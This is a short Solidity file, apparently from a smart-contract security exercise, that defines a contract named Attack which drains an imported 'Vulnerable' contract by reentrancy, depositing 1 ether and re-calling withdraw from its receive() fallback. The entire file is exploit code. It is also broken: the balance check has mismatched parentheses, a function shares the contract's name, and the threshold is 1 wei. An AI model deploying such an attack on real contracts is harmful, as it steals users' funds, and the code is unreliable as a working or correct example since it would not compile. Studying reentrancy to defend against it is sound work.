//SPDX-License-Identifier:mit
pragma solidity 0.8.20;
import "./Vulnerable.sol";

contract Attack {
    Vulnerable public vulnerable ;


constructor (address vulnerableAddress){
    vulnerable =Vulnerable(vulnerableAddress);
}
    function Attack () external  payable {
        vulnerable.deposit{value:1 ether}();
        vulnerable.withdraw();
        
    }

    receive () external payable {
        if(vulnerable).balance>=1){
            vulnerable.withdraw();
        }
    }
}